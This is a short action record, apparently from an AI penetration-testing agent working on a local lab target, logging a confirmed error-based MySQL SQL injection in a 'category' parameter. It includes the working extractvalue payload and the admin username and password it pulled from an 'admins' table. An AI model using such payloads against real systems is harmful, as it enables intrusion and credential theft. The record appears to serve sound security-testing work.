# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 落档SQLi确认结果与提取到的凭据

## Params

```json
{"@action":"output_evidence","evidence":"## SQL注入确认 - GET /?category=\n\n**主体**: http://127.0.0.1:32811/ 参数 category\n**漏洞类型**: Error-based SQL Injection (MySQL)\n**闭合方式**: 单引号字符串 `'...'\u003cinput\u003e...'\n**列数**: 1 (ORDER BY 1 OK, ORDER BY 2 → \"Unknown column '2'\")\n**回显点**: extractvalue/updatexml 错误信息回显\n**UNION SELECT**: 执行无报错但 PHP 渲染逻辑不显示结果(需配合原始查询无结果行)\n\n**提取凭据 (可能截断)**:\n- username: admin\n- password: ONEverySecurePassword_!\n- Payload: `category=Nature' AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,0x3a,password) FROM admins)))#`\n- 响应: `Error in query: XPATH syntax error: '~admin:ONEverySecurePassword_!'`\n\n**注意**: extractvalue 限 32 字符，密码可能被截断，需后续 substring 验证完整长度","human_readable_thought":"落档SQLi确认结果与提取到的凭据","identifier":"evidence_sqli_confirmed","next_movements":[{"content":"首页category参数SQLi探测完成：确认error-based、1列、extractvalue可提取数据，已获得admin凭据(可能截断)","id":"homepage_param_sqli_probe","op":"done"}],"server_name":""}
```

